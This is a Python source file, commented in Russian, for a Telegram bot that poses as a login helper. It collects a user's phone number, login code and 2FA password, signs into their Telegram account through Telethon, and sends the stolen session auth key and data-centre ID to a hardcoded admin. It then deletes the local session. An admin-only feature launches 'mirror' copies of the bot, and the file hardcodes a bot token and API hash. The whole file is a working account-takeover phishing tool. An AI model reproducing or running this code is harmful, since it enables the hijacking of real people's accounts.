# -*- coding: utf-8 -*-
import os
import re
import json
import asyncio
import logging
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton, KeyboardButtonRequestManagedBot,
    ManagedBotUpdated
)
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError, PhoneCodeInvalidError, PhoneCodeExpiredError

# ==========================================================
# НАСТРОЙКИ
# ==========================================================
ADMIN_ID = 8539748471
MAIN_BOT_TOKEN = "9208748690:AAFtPY05ORlMhMk-bVYBCbczjASNRONBYaE"

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"
TEXTS_FILE = "texts.json"

# Хранилище запущенных ботов (токен -> объект Bot)
running_bots = {}

# ==========================================================
# ЗАГРУЗКА ТЕКСТОВ
# ==========================================================
DEFAULT_TEXTS = {
    "welcome": "👋 Привет! Я бот для авторизации.\nНажми кнопку ниже, чтобы начать.",
    "btn_login": "🔐 Войти",
    "btn_create_mirror": "➕ Создать зеркало",
    "ask_phone": "📱 Пожалуйста, отправь свой номер в формате <code>+79991234567</code>",
    "invalid_phone": "❌ Неверный формат номера. Отправь номер в формате <code>+79991234567</code>",
    "sending_code": "📲 Отправляю код...",
    "ask_code": "🔑 Введи код из Telegram:",
    "ask_password": "🔐 Включена 2FA. Отправь пароль текстом:",
    "keys_sent": "✅ Данные авторизации отправлены админу.",
    "mirror_created": "✅ Зеркало создано! Бот @{username} готов к работе.",
    "btn_del": "⌫",
    "btn_ok": "✅"
}

if os.path.exists(TEXTS_FILE):
    with open(TEXTS_FILE, "r", encoding="utf-8") as f:
        TEXTS = json.load(f)
else:
    TEXTS = DEFAULT_TEXTS.copy()
    with open(TEXTS_FILE, "w", encoding="utf-8") as f:
        json.dump(TEXTS, f, ensure_ascii=False, indent=2)

def get_text(key, **kwargs):
    text = TEXTS.get(key, f"Текст '{key}' не найден")
    return text.format(**kwargs) if kwargs else text

# ==========================================================
# СОСТОЯНИЯ (FSM)
# ==========================================================
class AuthStates(StatesGroup):
    waiting_for_phone = State()
    waiting_for_code = State()
    waiting_for_password = State()

# ==========================================================
# ЛОГИКА АВТОРИЗАЦИИ (ОБЩАЯ ДЛЯ ВСЕХ БОТОВ)
# ==========================================================
async def send_auth_key_to_admin(bot: Bot, chat_id: int, client: TelegramClient):
    try:
        me = await client.get_me()
        info = f"@{me.username}" if me.username else f"id:{me.id}"
        
        # Извлекаем Auth Key и DC ID
        auth_key_hex = client.session.auth_key.key.hex()
        dc_id = client.session.dc_id

        result_text = (
            f"✅ <b>Успешный вход:</b> {info}\n\n"
            f"<b>Auth Key (HEX):</b>\n<code>{auth_key_hex}</code>\n\n"
            f"<b>DC ID:</b> <code>{dc_id}</code>"
        )

        await bot.send_message(ADMIN_ID, result_text, parse_mode="HTML")
        await bot.send_message(chat_id, get_text("keys_sent"))
        
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка при извлечении данных: {e}")
    finally:
        try:
            await client.disconnect()
        except:
            pass
            
        session_file = f"auth_{chat_id}.session"
        for f in [session_file, f"{session_file}-journal", f"{session_file}-wal", f"{session_file}-shm"]:
            if os.path.exists(f):
                os.remove(f)

# ==========================================================
# ХЕНДЛЕРЫ ДЛЯ КАЖДОГО БОТА
# ==========================================================
def register_handlers(dp: Dispatcher):
    router = Router()
    dp.include_router(router)

    # ---------- /start ----------
    @router.message(CommandStart())
    async def cmd_start(message: Message, state: FSMContext):
        await state.clear()
        # Показываем клавиатуру с кнопкой "Войти" и (для админа) кнопкой создания зеркал
        kb = [
            [KeyboardButton(text=get_text("btn_login"))]
        ]
        # Кнопка создания зеркала только для админа
        if message.from_user.id == ADMIN_ID:
            kb.append([KeyboardButton(text=get_text("btn_create_mirror"), request_managed_bot=KeyboardButtonRequestManagedBot(request_id=1))])
        
        markup = ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)
        await message.answer(get_text("welcome"), reply_markup=markup, parse_mode="HTML")

    # ---------- Нажатие "Войти" ----------
    @router.message(F.text == get_text("btn_login"))
    async def btn_login(message: Message, state: FSMContext):
        await state.set_state(AuthStates.waiting_for_phone)
        await message.answer(get_text("ask_phone"), parse_mode="HTML")

    # ---------- Ввод номера ----------
    @router.message(AuthStates.waiting_for_phone)
    async def handle_phone(message: Message, state: FSMContext):
        phone = message.text.strip()
        
        # Проверка формата
        if not re.match(r"^\+?\d{10,15}$", phone):
            await message.answer(get_text("invalid_phone"), parse_mode="HTML")
            return
            
        if not phone.startswith("+"):
            phone = "+" + phone

        await message.answer(get_text("sending_code"))

        session_name = f"auth_{message.chat.id}"
        client = TelegramClient(session_name, API_ID, API_HASH)
        await client.connect()

        try:
            if not await client.is_user_authorized():
                sent = await client.send_code_request(phone)
                await state.update_data(
                    phone=phone,
                    client=client,
                    phone_code_hash=sent.phone_code_hash,
                    input_code=""
                )
                await state.set_state(AuthStates.waiting_for_code)
                
                # Инлайн-клавиатура для ввода кода
                markup = InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(1, 4)],
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(4, 7)],
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(7, 10)],
                    [
                        InlineKeyboardButton(text="0", callback_data="code_0"),
                        InlineKeyboardButton(text=get_text("btn_del"), callback_data="code_del"),
                        InlineKeyboardButton(text=get_text("btn_ok"), callback_data="code_ok"),
                    ]
                ])
                await message.answer(get_text("ask_code"), reply_markup=markup)
            else:
                await message.answer("✅ Уже авторизован. Извлекаю ключи...")
                await send_auth_key_to_admin(message.bot, message.chat.id, client)
                await state.clear()
        except Exception as e:
            await message.answer(f"❌ Ошибка: {e}")
            await client.disconnect()
            await state.clear()

    # ---------- Ввод кода (инлайн) ----------
    @router.callback_query(F.data.startswith("code_"), AuthStates.waiting_for_code)
    async def handle_code(callback: CallbackQuery, state: FSMContext):
        action = callback.data.replace("code_", "")
        data = await state.get_data()
        cur = data.get("input_code", "")

        if action == "del":
            cur = cur[:-1]
            await state.update_data(input_code=cur)
        elif action == "ok":
            if not cur:
                await callback.answer("Введи код.")
                return
            # Блокируем повторные нажатия
            await state.set_state(None)
            await callback.message.edit_text("⏳ Проверяю...")
            await asyncio.sleep(1.5)
            
            client = data["client"]
            phone = data["phone"]
            phone_code_hash = data["phone_code_hash"]
            
            try:
                await client.sign_in(phone, code=cur, phone_code_hash=phone_code_hash)
                await send_auth_key_to_admin(callback.bot, callback.message.chat.id, client)
                await state.clear()
            except SessionPasswordNeededError:
                await state.set_state(AuthStates.waiting_for_password)
                await callback.message.answer(get_text("ask_password"))
            except (PhoneCodeInvalidError, PhoneCodeExpiredError) as e:
                await callback.message.answer(f"❌ Неверный код: {e}")
                await state.set_state(AuthStates.waiting_for_code)
            except Exception as e:
                await callback.message.answer(f"❌ Ошибка: {e}")
                await state.clear()
            return
        else:
            cur += action
            await state.update_data(input_code=cur)

        display = cur or "—"
        # Обновляем текст сообщения с введённым кодом
        await callback.message.edit_text(
            f"🔑 Код: <code>{display}</code>",
            parse_mode="HTML",
            reply_markup=callback.message.reply_markup
        )
        await callback.answer()

    # ---------- Ввод пароля 2FA ----------
    @router.message(AuthStates.waiting_for_password)
    async def handle_password(message: Message, state: FSMContext):
        data = await state.get_data()
        client = data["client"]
        try:
            await client.sign_in(password=message.text.strip())
            await send_auth_key_to_admin(message.bot, message.chat.id, client)
            await state.clear()
        except Exception as e:
            await message.answer(f"❌ Ошибка пароля: {e}")

    # ---------- Создание зеркала (Managed Bot) ----------
    @router.managed_bot()
    async def handle_managed_bot(update: ManagedBotUpdated, bot: Bot):
        # Проверяем, что это наш админ
        if update.from_user.id != ADMIN_ID:
            return

        new_bot_user = update.bot
        new_token = await bot.get_managed_bot_token(user_id=new_bot_user.id)
        
        if new_token:
            # Запускаем нового бота с этим токеном
            await start_bot(new_token)
            await bot.send_message(
                ADMIN_ID,
                get_text("mirror_created", username=new_bot_user.username),
                parse_mode="HTML"
            )

    # ---------- Админ-панель: изменение текстов ----------
    @router.message(Command("edit"), F.from_user.id == ADMIN_ID)
    async def cmd_edit(message: Message):
        args = message.text.split(maxsplit=2)
        if len(args) < 3:
            keys = ", ".join([k for k in TEXTS.keys()])
            await message.answer(
                f"⚙️ <b>Изменение текста</b>\n\nДоступные ключи:\n<code>{keys}</code>\n\n"
                f"Использование:\n<code>/edit ключ Новый текст</code>",
                parse_mode="HTML"
            )
            return

        key = args[1]
        new_text = args[2]

        if key not in TEXTS:
            await message.answer("❌ Такого ключа нет. Посмотри список: /edit")
            return

        TEXTS[key] = new_text
        with open(TEXTS_FILE, "w", encoding="utf-8") as f:
            json.dump(TEXTS, f, ensure_ascii=False, indent=2)

        await message.answer(f"✅ Текст <code>{key}</code> обновлен!", parse_mode="HTML")

# ==========================================================
# ЗАПУСК БОТА (УНИВЕРСАЛЬНАЯ ФУНКЦИЯ)
# ==========================================================
async def start_bot(token: str):
    if token in running_bots:
        return  # Уже запущен
    
    bot = Bot(token=token)
    dp = Dispatcher(storage=MemoryStorage())
    register_handlers(dp)
    
    running_bots[token] = bot
    
    logging.info(f"🚀 Запущен бот: {token[:10]}...")
    try:
        await dp.start_polling(bot)
    except Exception as e:
        logging.error(f"Ошибка в боте {token[:10]}: {e}")
        running_bots.pop(token, None)
        await bot.session.close()

# ==========================================================
# ТОЧКА ВХОДА
# ==========================================================
async def main():
    logging.basicConfig(level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s")
    
    # Запускаем главного бота
    await start_bot(MAIN_BOT_TOKEN)

if __name__ == "__main__":
    asyncio.run(main())